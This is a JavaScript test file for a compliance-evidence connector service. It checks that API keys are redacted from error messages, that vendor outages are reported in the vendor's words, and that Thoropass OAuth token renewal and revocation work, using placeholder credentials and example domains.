test('a tool that echoes the key back in a refusal: the key never reaches the person\'s answer', async () => {
  const r = rig([fake()], tool({ 'POST /controls/c1/evidence': (_u, init) => reply(400, { message: `bad header ${init.headers.authorization}` }) }))
  await r.service.connect(PERSON, { destination: 'faketool', fields: { apiKey: 'sk_live_ECHOED', region: 'us' } })
  const error = await r.service.send(PERSON, { destination: 'faketool', attestationId: 'att1', target: 'c1' }).catch((e) => e)
  assert.equal(error.code, 'refused')
  assert.equal(error.message.includes('sk_live_ECHOED'), false, error.message)
  assert.match(error.message, /bad header Bearer …/)
})

test('a tool that is down is said in its own words with its status, not as this server\'s failure', async () => {
  const { ActionError, toActionError } = await import('../web/app/server/actions/errors.mjs')
  const actions = evidenceActions(() => ({ send: async () => { throw new DestinationRefused(502, 'unreachable', 'Couldn\'t reach Drata. Try again in a minute.') }, list: async () => { throw new Error('db down') } }))
  const send = actions.find((a) => a.id === 'evidence.send')
  const error = await send.handler(PERSON, {}).catch((e) => e)
  assert.ok(error instanceof ActionError)
  assert.deepEqual([error.status, error.code, error.message], [502, 'unreachable', 'Couldn\'t reach Drata. Try again in a minute.'])
  assert.equal(toActionError(error), error, 'the registry passes it through: no stack logged for a vendor outage')
  // A real failure of this server stays one.
  const list = actions.find((a) => a.id === 'evidence.destinations')
  const internal = await list.handler(PERSON, {}).catch((e) => e)
  assert.equal(internal instanceof ActionError, false)
  assert.equal(toActionError(internal).code, 'internal_error')
})

test('Thoropass: Disconnect ends the grant at Thoropass when its revocation address is entered; a 401 renews the token once; settings removed mid sign-in are refused', async () => {
  const thoro = { authorizeUrl: 'https://app.thoropass.example/oauth/authorize', tokenUrl: 'https://api.thoropass.example/oauth/token', apiBase: 'https://api.thoropass.example', uploadPath: '/v1/evidence-requests/{target}/files', revocationUrl: 'https://api.thoropass.example/oauth/revoke', scopes: [] }
  const settings = { enable: ['thoropass'], thoropass: thoro }
  let uploads = 0
  const r = rig(KEY_CONNECTORS, async (url, init) => {
    if (url === thoro.tokenUrl) return reply(200, { access_token: 'tp_access', token_type: 'Bearer', expires_in: 3600, refresh_token: 'tp_refresh' })
    if (url === 'https://api.thoropass.example/v1/evidence-requests/er_1/files') {
      uploads += 1
      return init.headers.authorization === 'Bearer tp_renewed' ? reply(201, { id: 'f2' }) : reply(401, {})
    }
    return reply(404, {})
  }, { settings, apps: { thoropass: { clientId: 'tp', clientSecret: 'tps' } } })
  assert.equal(thoropassConfig(thoro).revocationUrl, thoro.revocationUrl)
  assert.equal(thoropassConfig({ ...thoro, revocationUrl: 'http://insecure' }).revocationUrl, null)
  await r.service.finishInstall({ kind: 'thoropass', userId: 'u1', redirectUri: 'https://app.example/cb' }, 'code1', { verifier: 'v1' })
  assert.equal(r.sealed.get('u1|evidence://thoropass').server.revocationEndpoint, thoro.revocationUrl)
  // The vault renews the grant when asked to (force), as credentials.mjs does under its lease.
  const forced = []
  const tokenFor = r.vault.tokenFor
  r.vault.tokenFor = async (userId, address, opts = {}) => {
    if (opts.force) { forced.push(address); return 'tp_renewed' }
    return tokenFor(userId, address)
  }
  const out = await r.service.send(PERSON, { destination: 'thoropass', attestationId: 'att1', target: 'er_1' })
  assert.deepEqual([out.ref, uploads, forced], ['f2', 2, ['evidence://thoropass']])
  assert.equal(r.accounts.get('u1:thoropass').status, 'active', 'an early-ended token is not a lost connection')
  // Disconnect: the vault revokes at the address stored with the grant, and the answer says so.
  r.vault.remove = async (userId, address) => ({ removed: r.sealed.delete(`${userId}|${address}`), revoked: true })
  assert.deepEqual(await r.service.disconnect(PERSON, { destination: 'thoropass' }), { disconnected: true, destination: 'thoropass', revoked: true })
  // An operator removes Thoropass's settings while someone is signing in: refused in words, nothing kept.
  const gone = rig(KEY_CONNECTORS, async () => reply(200, { access_token: 'x' }), { settings: { enable: ['thoropass'] }, apps: { thoropass: { clientId: 'tp', clientSecret: 'tps' } } })
  await assert.rejects(gone.service.finishInstall({ kind: 'thoropass', userId: 'u1', redirectUri: 'https://app.example/cb' }, 'code1', {}), { status: 400, code: 'not_configured' })
  assert.equal(gone.sealed.size, 0)
  assert.equal(gone.calls.length, 0)
})
